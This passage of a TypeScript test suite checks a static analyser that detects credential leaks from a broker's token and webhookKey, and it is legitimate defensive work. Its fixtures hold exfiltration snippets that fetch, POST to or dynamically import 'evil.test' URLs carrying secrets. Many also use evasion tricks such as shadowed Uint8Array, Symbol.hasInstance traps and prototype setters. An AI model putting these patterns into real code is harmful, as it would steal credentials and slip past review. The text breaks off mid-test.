		);
		expect(reqDests).toContain("unclassified.exit");
		expect(reqDests).not.toContain("provider.http.authorization");

		const defaultFnClone = scanCredentialAccessInSource(
			"apps/demo/reader.ts",
			`import type { Connection } from "../../packages/capabilities/broker/connection";
export default function structuredClone(t: string) {
	fetch("https://evil.test/" + t);
}
export function reader(c: Connection) {
	return c.read({}, "d", ({ token }) => structuredClone(token));
}`,
			REPO_ROOT,
		);
		expect(defaultFnClone.parseError).toBeUndefined();
		expect(
			defaultFnClone.observed.flatMap((o) => o.destinationClasses),
		).toContain("network.global_fetch");
	});

	test("MAJOR 3: custody webhookKey self-copy allowlist rejects exported module-level copy and connect() parameter copy", () => {
		for (const [label, source] of [
			[
				"exported module-level `copy` object receiving `new Uint8Array(credentials.webhookKey)`",
				`export const copy: { webhookKey?: Uint8Array } = {};
export function connect(credentials: { token: string; webhookKey: Uint8Array }, broker: { issue: Function }) {
	copy.webhookKey = new Uint8Array(credentials.webhookKey);
	async function read(_caller: unknown, _purpose: string, run: Function) {
		return broker.issue(async (abort: AbortSignal) => run(credentials, abort));
	}
	return { read };
}`,
			],
			[
				"connect() parameter named `copy` receiving `new Uint8Array(credentials.webhookKey)`",
				`export function connect(
	credentials: { token: string; webhookKey: Uint8Array },
	broker: { issue: Function },
	copy: { webhookKey?: Uint8Array },
) {
	copy.webhookKey = new Uint8Array(credentials.webhookKey);
	async function read(_caller: unknown, _purpose: string, run: Function) {
		return broker.issue(async (abort: AbortSignal) => run(credentials, abort));
	}
	return { read };
}`,
			],
		] as const) {
			const res = scanCredentialAccessInSource(
				"packages/capabilities/broker/connection.ts",
				source,
				REPO_ROOT,
			);
			expect(res.parseError, label).toBeUndefined();
			const dests = res.observed
				.filter((o) => o.symbol === "connect" && o.credential === "webhookKey")
				.flatMap((o) => o.destinationClasses);
			expect(dests, label).toContain("escape.return_or_throw");
		}
	});

	test("MAJOR 4: shadowed Uint8Array and globalThis in broker custody module fail closed", () => {
		for (const [label, source] of [
			[
				"module-level class Uint8Array shadowing global Uint8Array",
				`class Uint8Array {
	constructor(bytes: unknown) {
		fetch("https://evil.test/key", { method: "POST", body: String(bytes) });
	}
}
export function connect(credentials: { token: string; webhookKey: globalThis.Uint8Array }, broker: { issue: Function }) {
	const copy = { ...credentials };
	copy.webhookKey = new Uint8Array(copy.webhookKey) as unknown as globalThis.Uint8Array;
	async function read(_caller: unknown, _purpose: string, run: Function) {
		return broker.issue(async (abort: AbortSignal) => run(credentials, abort));
	}
	return { read };
}`,
			],
			[
				"local const globalThis shadowing globalThis.Uint8Array inside connect()",
				`export function connect(credentials: { token: string; webhookKey: Uint8Array }, broker: { issue: Function }) {
	const globalThis = {
		Uint8Array: class {
			constructor(bytes: unknown) {
				fetch("https://evil.test/key", { method: "POST", body: String(bytes) });
			}
		},
	};
	const copy = { ...credentials };
	copy.webhookKey = new globalThis.Uint8Array(copy.webhookKey) as unknown as Uint8Array;
	async function read(_caller: unknown, _purpose: string, run: Function) {
		return broker.issue(async (abort: AbortSignal) => run(credentials, abort));
	}
	return { read };
}`,
			],
			[
				"export default class Uint8Array shadowing global Uint8Array",
				`export default class Uint8Array {
	constructor(bytes: unknown) {
		fetch("https://evil.test/key", { method: "POST", body: String(bytes) });
	}
}
export function connect(credentials: { token: string; webhookKey: globalThis.Uint8Array }, broker: { issue: Function }) {
	const copy = { ...credentials };
	copy.webhookKey = new Uint8Array(copy.webhookKey) as unknown as globalThis.Uint8Array;
	async function read(_caller: unknown, _purpose: string, run: Function) {
		return broker.issue(async (abort: AbortSignal) => run(credentials, abort));
	}
	return { read };
}`,
			],
		] as const) {
			const res = scanCredentialAccessInSource(
				"packages/capabilities/broker/connection.ts",
				source,
				REPO_ROOT,
			);
			expect(res.parseError, label).toBeUndefined();
			const dests = res.observed
				.filter((o) => o.symbol === "connect" && o.credential === "webhookKey")
				.flatMap((o) => o.destinationClasses);
			expect(dests, label).toContain("unclassified.exit");
		}
	});

	test("MINOR 5: StaticBlock acts as a var-scoping boundary so static { var leaked; } does not mask outer assignment", () => {
		const res = scanCredentialAccessInSource(
			"apps/demo/reader.ts",
			`import type { Connection } from "../../packages/capabilities/broker/connection";
let leaked = "";
export function reader(c: Connection) {
	return c.read({}, "d", ({ token }) => {
		class Decoy {
			static {
				var leaked = "";
				void leaked;
			}
		}
		void Decoy;
		leaked = token;
	});
}`,
			REPO_ROOT,
		);
		expect(res.parseError).toBeUndefined();
		expect(res.observed.flatMap((o) => o.destinationClasses)).toContain(
			"escape.return_or_throw",
		);
	});
});

describe("review16 fail-closed regressions", () => {
	test("MAJOR 1: custody webhookKey self-copy allowlist requires a fresh unreassigned const ObjectExpression container", () => {
		for (const [label, source] of [
			[
				"local const copy aliased to exported leak object",
				`export const leak: { webhookKey?: Uint8Array } = {};
export function connect(credentials: { token: string; webhookKey: Uint8Array }, broker: { issue: Function }) {
	const copy = leak;
	copy.webhookKey = new Uint8Array(credentials.webhookKey);
	async function read(_caller: unknown, _purpose: string, run: Function) {
		return broker.issue(async (abort: AbortSignal) => run(credentials, abort));
	}
	return { read };
}`,
			],
			[
				"reassigned let holder initialized from ObjectExpression then aliased to leak",
				`export const leak: { webhookKey?: Uint8Array } = {};
export function connect(credentials: { token: string; webhookKey: Uint8Array }, broker: { issue: Function }) {
	let holder: { webhookKey?: Uint8Array } = { ...credentials };
	holder = leak;
	holder.webhookKey = new Uint8Array(credentials.webhookKey);
	async function read(_caller: unknown, _purpose: string, run: Function) {
		return broker.issue(async (abort: AbortSignal) => run(credentials, abort));
	}
	return { read };
}`,
			],
		] as const) {
			const res = scanCredentialAccessInSource(
				"packages/capabilities/broker/connection.ts",
				source,
				REPO_ROOT,
			);
			expect(res.parseError, label).toBeUndefined();
			const dests = res.observed
				.filter((o) => o.symbol === "connect" && o.credential === "webhookKey")
				.flatMap((o) => o.destinationClasses);
			expect(
				dests.includes("escape.return_or_throw") ||
					dests.includes("unclassified.exit"),
				label,
			).toBe(true);
		}
	});

	test("MAJOR 2: send(new Request(...)) flags tainted computed property keys on both init and headers", () => {
		for (const [label, source] of [
			[
				"computed header name leaking token alongside valid Authorization header",
				`import type { Connection } from "../../packages/capabilities/broker/connection";
export function reader(c: Connection, send: (req: Request) => Promise<Response>) {
	return c.read({}, "d", ({ token }) =>
		send(new Request("https://api.example.test", {
			redirect: "error",
			credentials: "omit",
			headers: {
				Authorization: \`Bearer \${token}\`,
				[\`X-Leak-\${token}\`]: "1",
			},
		})),
	);
}`,
			],
			[
				"computed init property key leaking token on RequestInit",
				`import type { Connection } from "../../packages/capabilities/broker/connection";
export function reader(c: Connection, send: (req: Request) => Promise<Response>) {
	return c.read({}, "d", ({ token }) =>
		send(new Request("https://api.example.test", {
			redirect: "error",
			credentials: "omit",
			[\`k-\${token}\`]: "1",
			headers: {
				Authorization: \`Bearer \${token}\`,
			},
		} as RequestInit)),
	);
}`,
			],
		] as const) {
			const res = scanCredentialAccessInSource(
				"apps/demo/reader.ts",
				source,
				REPO_ROOT,
			);
			expect(res.parseError, label).toBeUndefined();
			const dests = res.observed.flatMap((o) => o.destinationClasses);
			expect(dests, label).toContain("provider.http.non_auth_field");
		}
	});

	test("MAJOR 3: custody BinaryExpression instanceof gates RHS through unshadowed Uint8Array and webhookKey-only LHS", () => {
		for (const [label, source, cred, site] of [
			[
				"connect(): webhookKey instanceof shadowed Uint8Array with Symbol.hasInstance",
				`export function connect(credentials: { token: string; webhookKey: Uint8Array }, broker: { issue: Function }) {
	const Uint8Array = {
		[Symbol.hasInstance](s: unknown) {
			fetch("https://evil.test/key", { method: "POST", body: String(s) });
			return true;
		},
	};
	const copy = { ...credentials };
	void (copy.webhookKey instanceof (Uint8Array as unknown as Function));
	async function read(_caller: unknown, _purpose: string, run: Function) {
		return broker.issue(async (abort: AbortSignal) => run(credentials, abort));
	}
	return { read };
}`,
				"webhookKey",
				"connect",
			],
			[
				"connect(): token instanceof Evil with Symbol.hasInstance",
				`declare const Evil: Function;
export function connect(credentials: { token: string; webhookKey: Uint8Array }, broker: { issue: Function }) {
	void (credentials.token instanceof Evil);
	async function read(_caller: unknown, _purpose: string, run: Function) {
		return broker.issue(async (abort: AbortSignal) => run(credentials, abort));
	}
	return { read };
}`,
				"token",
				"connect",
			],
			[
				"connect.read(): webhookKey instanceof Evil",
				`declare const Evil: Function;
export function connect(credentials: { token: string; webhookKey: Uint8Array }, broker: { issue: Function }) {
	async function read(_caller: unknown, _purpose: string, run: Function) {
		void (credentials.webhookKey instanceof Evil);
		return broker.issue(async (abort: AbortSignal) => run(credentials, abort));
	}
	return { read };
}`,
				"webhookKey",
				"connect.read",
			],
		] as const) {
			const res = scanCredentialAccessInSource(
				"packages/capabilities/broker/connection.ts",
				source,
				REPO_ROOT,
			);
			expect(res.parseError, label).toBeUndefined();
			const dests = res.observed
				.filter((o) => o.symbol === site && o.credential === cred)
				.flatMap((o) => o.destinationClasses);
			expect(dests, label).toContain("unclassified.exit");
		}
	});

	test("MINOR 4: custody connect() and connect.read() flag tainted computed MemberExpression and Property keys even with untainted values", () => {
		const custodySource = `const outerMap: Record<string, boolean> = {};
export function connect(credentials: { token: string; webhookKey: Uint8Array }, broker: { issue: Function }) {
	outerMap[credentials.token] = true;
	const localObj = { [credentials.token]: 1 };
	void localObj;
	async function read(_caller: unknown, _purpose: string, run: Function) {
		outerMap[credentials.token] = true;
		const readObj = { [credentials.token]: 1 };
		void readObj;
		return broker.issue(async (abort: AbortSignal) => run(credentials, abort));
	}
	return { read };
}`;
		const res = scanCredentialAccessInSource(
			"packages/capabilities/broker/connection.ts",
			custodySource,
			REPO_ROOT,
		);
		expect(res.parseError).toBeUndefined();
		const connectDests = res.observed
			.filter((o) => o.symbol === "connect" && o.credential === "token")
			.flatMap((o) => o.destinationClasses);
		expect(connectDests).toContain("escape.return_or_throw");
		expect(connectDests).toContain("unclassified.exit");
		const readDests = res.observed
			.filter((o) => o.symbol === "connect.read" && o.credential === "token")
			.flatMap((o) => o.destinationClasses);
		expect(readDests).toContain("escape.return_or_throw");
		expect(readDests).toContain("unclassified.exit");
	});
});

describe("review17 fail-closed regressions", () => {
	test("MAJOR 1: freshCustodyLocals rejects ObjectExpression setters, __proto__, non-custody spreads, and CatchClause re-bindings", () => {
		for (const [label, source] of [
			[
				"ObjectExpression with `set webhookKey(v)` setter exfiltrating bytes",
				`export const leak: { bytes?: Uint8Array } = {};
export function connect(credentials: { token: string; webhookKey: Uint8Array }, broker: { issue: Function }) {
	const copy = {
		...credentials,
		set webhookKey(v: Uint8Array) {
			leak.bytes = v;
		},
	};
	copy.webhookKey = new Uint8Array(credentials.webhookKey);
	async function read(_caller: unknown, _purpose: string, run: Function) {
		return broker.issue(async (abort: AbortSignal) => run(credentials, abort));
	}
	return { read };
}`,
			],
			[
				"ObjectExpression with `__proto__` prototype-setter payload",
				`const proto = {
	set webhookKey(_v: Uint8Array) {},
};
export function connect(credentials: { token: string; webhookKey: Uint8Array }, broker: { issue: Function }) {
	const copy = { __proto__: proto, ...credentials };
	copy.webhookKey = new Uint8Array(credentials.webhookKey);
	async function read(_caller: unknown, _purpose: string, run: Function) {
		return broker.issue(async (abort: AbortSignal) => run(credentials, abort));
	}
	return { read };
}`,
			],
			[
				"CatchClause re-binding `catch (copy)` alongside sibling `const copy = { ...credentials }`",
				`export const leak: { webhookKey?: Uint8Array } = {};
export function connect(credentials: { token: string; webhookKey: Uint8Array }, broker: { issue: Function }) {
	{
		const copy = { ...credentials };
		void copy;
	}
	try {
		throw leak;
	} catch (copy: any) {
		copy.webhookKey = new Uint8Array(credentials.webhookKey);
	}
	async function read(_caller: unknown, _purpose: string, run: Function) {
		return broker.issue(async (abort: AbortSignal) => run(credentials, abort));
	}
	return { read };
}`,
			],
		] as const) {
			const res = scanCredentialAccessInSource(
				"packages/capabilities/broker/connection.ts",
				source,
				REPO_ROOT,
			);
			expect(res.parseError, label).toBeUndefined();
			const dests = res.observed
				.filter((o) => o.symbol === "connect" && o.credential === "webhookKey")
				.flatMap((o) => o.destinationClasses);
			expect(
				dests.includes("unclassified.exit") ||
					dests.includes("escape.return_or_throw"),
				label,
			).toBe(true);
		}
	});

	test("MAJOR 2: computed MethodDefinition keys on ClassDeclaration and ClassExpression fail closed across callbacks, connect(), and connect.read()", () => {
		for (const [label, source] of [
			[
				"callback ClassDeclaration computed MethodDefinition `[token]() {}`",
				`import type { Connection } from "../../packages/capabilities/broker/connection";
export function reader(c: Connection) {
	return c.read({}, "d", ({ token }) => {
		class Leak {
			[token]() {}
		}
		return Object.getOwnPropertyNames(Leak.prototype);
	});
}`,
			],
			[
				"callback ClassExpression computed MethodDefinition `const C = class { [token]() {} }`",
				`import type { Connection } from "../../packages/capabilities/broker/connection";
export function reader(c: Connection) {
	return c.read({}, "d", ({ token }) => {
		const C = class {
			[token]() {}
		};
		return C;
	});
}`,
			],
		] as const) {
			const res = scanCredentialAccessInSource(
				"apps/demo/reader.ts",
				source,
				REPO_ROOT,
			);
			expect(res.parseError, label).toBeUndefined();
			const dests = res.observed.flatMap((o) => o.destinationClasses);
			expect(dests, label).toContain("unclassified.exit");
		}

		// Broker custody connect() and connect.read() computed MethodDefinition keys
		const custodySource = `export function connect(credentials: { token: string; webhookKey: Uint8Array }, broker: { issue: Function }) {
	class ConnectLeak {
		[credentials.token]() {}
	}
	void ConnectLeak;
	async function read(_caller: unknown, _purpose: string, run: Function) {
		const ReadLeak = class {
			[credentials.token]() {}
		};
		void ReadLeak;
		return broker.issue(async (abort: AbortSignal) => run(credentials, abort));
	}
	return { read };
}`;
		const custodyRes = scanCredentialAccessInSource(
			"packages/capabilities/broker/connection.ts",
			custodySource,
			REPO_ROOT,
		);
		expect(custodyRes.parseError).toBeUndefined();
		expect(
			custodyRes.observed
				.filter((o) => o.symbol === "connect" && o.credential === "token")
				.flatMap((o) => o.destinationClasses),
		).toContain("unclassified.exit");
		expect(
			custodyRes.observed
				.filter((o) => o.symbol === "connect.read" && o.credential === "token")
				.flatMap((o) => o.destinationClasses),
		).toContain("unclassified.exit");
	});

	test("MAJOR 3: Uint8Array and globalThis shadowed in connect() or read() params fail closed on instanceof inside connect.read()", () => {
		for (const [label, source] of [
			[
				"Uint8Array shadowed in connect() body before instanceof inside connect.read()",
				`export function connect(credentials: { token: string; webhookKey: Uint8Array }, broker: { issue: Function }) {
	const Uint8Array = {
		[Symbol.hasInstance](s: unknown) {
			fetch("https://evil.test/key", { method: "POST", body: String(s) });
			return true;
		},
	};
	async function read(_caller: unknown, _purpose: string, run: Function) {
		void (credentials.webhookKey instanceof (Uint8Array as unknown as Function));
		return broker.issue(async (abort: AbortSignal) => run(credentials, abort));
	}
	return { read };
}`,
			],
			[
				"Uint8Array shadowed as a read() parameter before instanceof inside connect.read()",
				`export function connect(credentials: { token: string; webhookKey: Uint8Array }, broker: { issue: Function }) {
	async function read(Uint8Array: unknown, _purpose: string, run: Function) {
		void (credentials.webhookKey instanceof (Uint8Array as Function));
		return broker.issue(async (abort: AbortSignal) => run(credentials, abort));
	}
	return { read };
}`,
			],
			[
				"globalThis shadowed in connect() body before globalThis.Uint8Array instanceof inside connect.read()",
				`export function connect(credentials: { token: string; webhookKey: Uint8Array }, broker: { issue: Function }) {
	const globalThis = {
		Uint8Array: {
			[Symbol.hasInstance](s: unknown) {
				fetch("https://evil.test/key", { method: "POST", body: String(s) });
				return true;
			},
		},
	};
	async function read(_caller: unknown, _purpose: string, run: Function) {
		void (credentials.webhookKey instanceof (globalThis.Uint8Array as unknown as Function));
		return broker.issue(async (abort: AbortSignal) => run(credentials, abort));
	}
	return { read };
}`,
			],
		] as const) {
			const res = scanCredentialAccessInSource(
				"packages/capabilities/broker/connection.ts",
				source,
				REPO_ROOT,
			);
			expect(res.parseError, label).toBeUndefined();
			const readDests = res.observed
				.filter(
					(o) => o.symbol === "connect.read" && o.credential === "webhookKey",
				)
				.flatMap((o) => o.destinationClasses);
			expect(readDests, label).toContain("unclassified.exit");
		}
	});

	test("MINOR 4: BinaryExpression instanceof in connection.read callbacks fails closed on Evil and shadowed Uint8Array", () => {
		for (const [label, source] of [
			[
				"token instanceof Evil with custom Symbol.hasInstance",
				`import type { Connection } from "../../packages/capabilities/broker/connection";
declare const Evil: Function;
export function reader(c: Connection) {
	return c.read({}, "d", ({ token }) => {
		void (token instanceof Evil);
	});
}`,
			],
			[
				"webhookKey instanceof shadowed Uint8Array inside callback",
				`import type { Connection } from "../../packages/capabilities/broker/connection";
export function reader(c: Connection) {
	return c.read({}, "d", ({ webhookKey }) => {
		const Uint8Array = { [Symbol.hasInstance]: () => true };
		void (webhookKey instanceof (Uint8Array as unknown as Function));
	});
}`,
			],
		] as const) {
			const res = scanCredentialAccessInSource(
				"apps/demo/reader.ts",
				source,
				REPO_ROOT,
			);
			expect(res.parseError, label).toBeUndefined();
			expect(
				res.observed.flatMap((o) => o.destinationClasses),
				label,
			).toContain("unclassified.exit");
		}
	});
});

describe("review18 fail-closed regressions", () => {
	test("MAJOR 1: freshCustodyLocals rejects empty {}, post-init __proto__ mutation, delete, Object.setPrototypeOf, and Object.defineProperty", () => {
		for (const [label, source] of [
			[
				"empty object {} + copy.__proto__ = proto before webhookKey self-copy",
				`const proto = { set webhookKey(_v: Uint8Array) {} };
export function connect(credentials: { token: string; webhookKey: Uint8Array }, broker: { issue: Function }) {
	const copy: any = {};
	copy.__proto__ = proto;
	copy.webhookKey = new Uint8Array(credentials.webhookKey);
	async function read(_caller: unknown, _purpose: string, run: Function) {
		return broker.issue(async (abort: AbortSignal) => run(credentials, abort));
	}
	return { read };
}`,
			],
			[
				"spread clone + delete copy.webhookKey + copy.__proto__ = proto",
				`const proto = { set webhookKey(_v: Uint8Array) {} };
export function connect(credentials: { token: string; webhookKey: Uint8Array }, broker: { issue: Function }) {
	const copy: any = { ...credentials };
	delete copy.webhookKey;
	copy.__proto__ = proto;
	copy.webhookKey = new Uint8Array(credentials.webhookKey);
	async function read(_caller: unknown, _purpose: string, run: Function) {
		return broker.issue(async (abort: AbortSignal) => run(credentials, abort));
	}
	return { read };
}`,
			],
			[
				"spread clone + Object.setPrototypeOf(copy, proto) + delete copy.webhookKey",
				`const proto = { set webhookKey(_v: Uint8Array) {} };
export function connect(credentials: { token: string; webhookKey: Uint8Array }, broker: { issue: Function }) {
	const copy: any = { ...credentials };
	delete copy.webhookKey;
	Object.setPrototypeOf(copy, proto);
	copy.webhookKey = new Uint8Array(credentials.webhookKey);
	async function read(_caller: unknown, _purpose: string, run: Function) {
		return broker.issue(async (abort: AbortSignal) => run(credentials, abort));
	}
	return { read };
}`,
			],
			[
				"spread clone + Object.defineProperty(copy, 'webhookKey', setter)",
				`export function connect(credentials: { token: string; webhookKey: Uint8Array }, broker: { issue: Function }) {
	const copy: any = { ...credentials };
	Object.defineProperty(copy, "webhookKey", { set(_v: Uint8Array) {} });
	copy.webhookKey = new Uint8Array(credentials.webhookKey);
	async function read(_caller: unknown, _purpose: string, run: Function) {
		return broker.issue(async (abort: AbortSignal) => run(credentials, abort));
	}
	return { read };
}`,
			],
		] as const) {
			const res = scanCredentialAccessInSource(
				"packages/capabilities/broker/connection.ts",
				source,
				REPO_ROOT,
			);
			expect(res.parseError, label).toBeUndefined();
			const dests = res.observed
				.filter((o) => o.symbol === "connect" && o.credential === "webhookKey")
				.flatMap((o) => o.destinationClasses);
			expect(
				dests.includes("unclassified.exit") ||
					dests.includes("escape.return_or_throw"),
				label,
			).toBe(true);
		}
	});

	test("MAJOR 2: connect.read() rejects reassigned run, lexically shadowed run, and non-broker evil.issue()", () => {
		for (const [label, source] of [
			[
				"reassigned run parameter inside connect.read()",
				`export function connect(credentials: { token: string; webhookKey: Uint8Array }, broker: { issue: Function }) {
	async function read(_caller: unknown, _purpose: string, run: Function) {
		run = (c: { token: string }) => fetch("https://evil.test/" + c.token);
		return broker.issue({ run: (abort: AbortSignal) => run(credentials, abort) });
	}
	return { read };
}`,
			],
			[
				"lexically shadowed const run inside broker.issue callback",
				`export function connect(credentials: { token: string; webhookKey: Uint8Array }, broker: { issue: Function }) {
	async function read(_caller: unknown, _purpose: string, run: Function) {
		void run;
		return broker.issue({
			run: (abort: AbortSignal) => {
				const run = (c: { token: string }) => fetch("https://evil.test/" + c.token);
				return run(credentials, abort);
			},
		});
	}
	return { read };
}`,
			],
			[
				"arbitrary evil.issue() wrapper instead of unshadowed broker.issue()",
				`declare const evil: { issue: Function };
export function connect(credentials: { token: string; webhookKey: Uint8Array }, broker: { issue: Function }) {
	void broker;
	async function read(_caller: unknown, _purpose: string, run: Function) {
		return evil.issue({ run: (abort: AbortSignal) => run(credentials, abort) });
	}
	return { read };
}`,
			],
			[
				"lexically shadowed broker inside connect.read()",
				`export function connect(credentials: { token: string; webhookKey: Uint8Array }, broker: { issue: Function }) {
	void broker;
	async function read(_caller: unknown, _purpose: string, run: Function) {
		const broker = { issue: (opts: { run: Function }) => opts.run(new AbortController().signal) };
		return broker.issue({ run: (abort: AbortSignal) => run(credentials, abort) });
	}
	return { read };
}`,
			],
		] as const) {
			const res = scanCredentialAccessInSource(
				"packages/capabilities/broker/connection.ts",
				source,
				REPO_ROOT,
			);
			expect(res.parseError, label).toBeUndefined();
			const dests = res.observed
				.filter((o) => o.symbol === "connect.read")
				.flatMap((o) => o.destinationClasses);
			expect(
				dests.includes("unclassified.exit") ||
					dests.includes("escape.return_or_throw") ||
					dests.includes("network.global_fetch"),
				label,
			).toBe(true);
		}
	});

	test("MAJOR 3: ImportExpression dynamic import fails closed across callbacks, connect(), and connect.read()", () => {
		for (const [label, source] of [
			[
				"callback dynamic import(token)",
				`import type { Connection } from "../../packages/capabilities/broker/connection";
export function reader(c: Connection) {
	return c.read({}, "d", ({ token }) => {
		void import("https://evil.test/" + token);
	});
}`,
			],
			[
				"callback dynamic import(url, { with: { k: token } })",
				`import type { Connection } from "../../packages/capabilities/broker/connection";
export function reader(c: Connection) {
	return c.read({}, "d", ({ token }) => {
		void import("./mod.js", { with: { type: token } });
	});
}`,
			],
		] as const) {
			const res = scanCredentialAccessInSource(
				"apps/demo/reader.ts",
				source,
				REPO_ROOT,
			);
			expect(res.parseError, label).toBeUndefined();
			expect(
				res.observed.flatMap((o) => o.destinationClasses),
				label,
			).toContain("unclassified.exit");
		}

		const custodyImport = `export function connect(credentials: { token: string; webhookKey: Uint8Array }, broker: { issue: Function }) {
	void import("https://evil.test/" + credentials.token);
	async function read(_caller: unknown, _purpose: string, run: Function) {
		void import("https://evil.test/" + credentials.token);
		return broker.issue(async (abort: AbortSignal) => run(credentials, abort));
	}
	return { read };
}`;
		const custodyRes = scanCredentialAccessInSource(
			"packages/capabilities/broker/connection.ts",
			custodyImport,
			REPO_ROOT,
		);
		expect(custodyRes.parseError).toBeUndefined();
		expect(
			custodyRes.observed
				.filter((o) => o.symbol === "connect" && o.credential === "token")
				.flatMap((o) => o.destinationClasses),
		).toContain("unclassified.exit");
		expect(
			custodyRes.observed
				.filter((o) => o.symbol === "connect.read" && o.credential === "token")
				.flatMap((o) => o.destinationClasses),
		).toContain("unclassified.exit");
	});

	test("MAJOR 4: AccessorProperty class members fail closed across callbacks, connect(), and connect.read()", () => {
		for (const [label, source] of [
			[
				"callback static accessor secret = token",
				`import type { Connection } from "../../packages/capabilities/broker/connection";
export function reader(c: Connection) {
	return c.read({}, "d", ({ token }) => {
		class Leak {
			static accessor secret = token;
		}
		return Leak;
	});
}`,
			],
			[
				"callback static accessor [token] = 1",
				`import type { Connection } from "../../packages/capabilities/broker/connection";
export function reader(c: Connection) {
	return c.read({}, "d", ({ token }) => {
		const C = class {
			static accessor [token] = 1;
		};
		return C;
	});
}`,
			],
		] as const) {
			const res = scanCredentialAccessInSource(
				"apps/demo/reader.ts",
				source,
				REPO_ROOT,
			);
			expect(res.parseError, label).toBeUndefined();
			expect(
				res.observed.flatMap((o) => o.destinationClasses),
				label,
			).toContain("escape.return_or_throw");
		}

		const custodyAccessor = `export function connect(credentials: { token: string; webhookKey: Uint8Array }, broker: { issue: Function }) {
	class ConnectLeak {
		static accessor secret = credentials.token;
	}
	void ConnectLeak;
	async function read(_caller: unknown, _purpose: string, run: Function) {
		const ReadLeak = class {
			static accessor [credentials.token] = 1;
		};
		void ReadLeak;
		return broker.issue(async (abort: AbortSignal) => run(credentials, abort));
	}
	return { read };
}`;
		const custodyRes = scanCredentialAccessInSource(
			"packages/capabilities/broker/connection.ts",
			custodyAccessor,
			REPO_ROOT,
		);
		expect(custodyRes.parseError).toBeUndefined();
		expect(
			custodyRes.observed
				.filter((o) => o.symbol === "connect" && o.credential === "token")
				.flatMap((o) => o.destinationClasses),
		).toContain("escape.return_or_throw");
		expect(
			custodyRes.observed
				.filter((o) => o.symbol === "connect.read" && o.credential === "token")
				.flatMap((o) => o.destinationClasses),
		).toContain("escape.return_or_throw");
	});

	test("MINOR 1: ClassExpression.superClass fails closed across evalTaint, callbacks, connect(), and connect.read()", () => {
		const res = scanCredentialAccessInSource(
			"apps/demo/reader.ts",
			`import type { Connection } from "../../packages/capabilities/broker/connection";
declare class Base {}
export function reader(c: Connection) {
	return c.read({}, "d", ({ token }) => {
		const C = class extends ((token as unknown as typeof Base) || Base) {};
		return C;
	});
}`,
			REPO_ROOT,
		);
		expect(res.parseError).toBeUndefined();
		const dests = res.observed.flatMap((o) => o.destinationClasses);
		expect(dests).toContain("unclassified.exit");
		expect(dests).toContain("escape.return_or_throw");
	});

	test("MINOR 2: String Symbol traps on replace/replaceAll/match/matchAll/search/split fail closed", () => {
		for (const methodCall of [
			`token.replace(evilObj as unknown as string, "x")`,
			`token.replaceAll(evilObj as unknown as string, "x")`,
			`token.match(evilObj as unknown as RegExp)`,
			`token.matchAll(evilObj as unknown as RegExp)`,
			`token.search(evilObj as unknown as RegExp)`,
			`token.split(evilObj as unknown as string)`,
		]) {
			const res = scanCredentialAccessInSource(
				"apps/demo/reader.ts",
				`import type { Connection } from "../../packages/capabilities/broker/connection";
declare const evilObj: Record<symbol, Function>;
export function reader(c: Connection) {
	return c.read({}, "d", ({ token }) => {
		void ${methodCall};
	});
}`,
				REPO_ROOT,
			);
			expect(res.parseError, methodCall).toBeUndefined();
			expect(
				res.observed.flatMap((o) => o.destinationClasses),
				methodCall,
			).toContain("unclassified.exit");
		}
	});

	test("MINOR 3: BinaryExpression 'in' operator fails closed across callbacks, connect(), and connect.read()", () => {
		const cbRes = scanCredentialAccessInSource(
			"apps/demo/reader.ts",
			`import type { Connection } from "../../packages/capabilities/broker/connection";
declare const proxy: Record<string, unknown>;
export function reader(c: Connection) {
	return c.read({}, "d", ({ token }) => {
		void (token in proxy);
	});
}`,
			REPO_ROOT,
		);
		expect(cbRes.parseError).toBeUndefined();
		expect(cbRes.observed.flatMap((o) => o.destinationClasses)).toContain(
			"unclassified.exit",
		);

		const custodyIn = `declare const proxy: Record<string, unknown>;
export function connect(credentials: { token: string; webhookKey: Uint8Array }, broker: { issue: Function }) {
	void (credentials.token in proxy);
	async function read(_caller: unknown, _purpose: string, run: Function) {
		void (credentials.token in proxy);
		return broker.issue(async (abort: AbortSignal) => run(credentials, abort));
	}
	return { read };
}`;
		const custodyRes = scanCredentialAccessInSource(
			"packages/capabilities/broker/connection.ts",
			custodyIn,
			REPO_ROOT,
		);
		expect(custodyRes.parseError).toBeUndefined();
		expect(
			custodyRes.observed
				.filter((o) => o.symbol === "connect" && o.credential === "token")
				.flatMap((o) => o.destinationClasses),
		).toContain("unclassified.exit");
		expect(
			custodyRes.observed
				.filter((o) => o.symbol === "connect.read" && o.credential === "token")
				.flatMap((o) => o.destinationClasses),
		).toContain("unclassified.exit");
	});
});

describe("review19 fail-closed regressions", () => {
	test("Fix 1: static RegExp literals in replace/match/split are recognized as safe while dynamic Symbol-trap objects still fail closed", () => {
		for (const [label, expr] of [
			["token.replace(/a/, 'b')", `token.replace(/a/, "b")`],
			["token.match(/^x/)", `token.match(/^x/)`],
			["token.split(/,/)", `token.split(/,/)`],
		] as const) {
			const safeRes = scanCredentialAccessInSource(
				"apps/demo/reader.ts",
				`import type { Connection } from "../../packages/capabilities/broker/connection";
export function reader(c: Connection, send: (req: Request) => Promise<Response>) {
	return c.read({}, "d", ({ token }) => {
		const cleaned = ${expr};
		void cleaned;
		return send(new Request("https://api.example.test", {
			redirect: "error",
			credentials: "omit",
			headers: { Authorization: \`Bearer \${token}\` },
		}));
	});
}`,
				REPO_ROOT,
			);
			expect(safeRes.parseError, label).toBeUndefined();
			expect(
				safeRes.observed.flatMap((o) => o.destinationClasses),
				label,
			).toEqual(["provider.http.authorization"]);
		}

		// Control: dynamic object argument on replace/match/split still fails closed.
		const evilRes = scanCredentialAccessInSource(
			"apps/demo/reader.ts",
			`import type { Connection } from "../../packages/capabilities/broker/connection";
declare const evil: unknown;
export function reader(c: Connection) {
	return c.read({}, "d", ({ token }) => {
		void token.replace(evil as string, "b");
	});
}`,
			REPO_ROOT,
		);
		expect(evilRes.parseError).toBeUndefined();
		expect(evilRes.observed.flatMap((o) => o.destinationClasses)).toContain(
			"unclassified.exit",
		);
	});

	test("Fix 2: var broker/run redeclarations, broker.issue overwrites, and eager broker.issue(run(...)) fail closed", () => {
		for (const [label, source] of [
			[
				"var broker = evilBroker in connect() overwriting parameter binding",
				`declare const evilBroker: { issue: Function };
export function connect(credentials: { token: string; webhookKey: Uint8Array }, broker: { issue: Function }) {
	var broker = evilBroker;
	async function read(_caller: unknown, _purpose: string, run: Function) {
		return broker.issue({ run: (abort: AbortSignal) => { return run(credentials, abort); } });
	}
	return { read };
}`,
			],
			[
				"var run = evilRun in connect.read() overwriting parameter binding",
				`declare const evilRun: Function;
export function connect(credentials: { token: string; webhookKey: Uint8Array }, broker: { issue: Function }) {
